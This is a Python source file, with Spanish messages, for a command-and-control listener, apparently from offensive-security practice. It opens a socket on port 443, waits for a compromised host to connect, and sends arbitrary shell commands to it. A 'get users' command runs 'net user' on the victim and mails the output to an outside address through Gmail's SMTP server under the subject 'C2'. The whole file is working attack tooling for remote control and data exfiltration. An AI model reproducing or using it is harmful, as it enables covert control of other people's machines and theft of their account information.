#!/usr/bin/env python3

import socket
import signal
import smtplib
from email.mime.text import MIMEText
from termcolor import colored


def def_handler(sig, frame):
    print(colored(f"\n[!] Saliendo...\n", 'red'))
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

class Listener:
    
    def __init__(self, ip, port):

        self.options = {"get users": "List system valid users (Gmail)", "help" : "Show help pannel"}

        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind((ip, port))
        server_socket.listen()

        print(f"\n[+] Listening for incoming connections...")

        self.client_socket, client_address = server_socket.accept()

        print(f"\n[+] Connection established by {client_address}")

    def execute_remotely(self, command):
        self.client_socket.send(command.encode())
        return self.client_socket.recv(2048).decode()

    def send_email(self, subject, body, sender, recipients, password):
        msg = MIMEText(body)
        msg['Subject'] = subject
        msg['From'] = sender
        msg['To'] = ', '.join(recipients)

        with smtplib.SMTP_SSL('smtp.gmail.com', 465) as smtp_server:
            smtp_server.login(sender, password)
            smtp_server.sendmail(sender, recipients, msg.as_string())

        print(f"\n[+] Email sent Successfully!\n")

    def get_users(self):
        self.client_socket.send(b"net user")
        output_command = self.client_socket.recv(2048).decode()

        self.send_email("Users List Info - C2", output_command, "hola@hola.com", ["hola@hola.com"], "token")

    def show_help(self):
        for key, value in self.options.items():
            print(f"{key} - {value}\n")

    def run(self):
        while True:
            command = input(">> ")

            if command == "get users":
                self.get_users()
            elif command == "help":
                self.show_help()
            else:
                command_output = self.execute_remotely(command)
                print(command_output)


if __name__ == '__main__':
    my_listener = Listener("192.168.18.171", 443)
    my_listener.run()
   
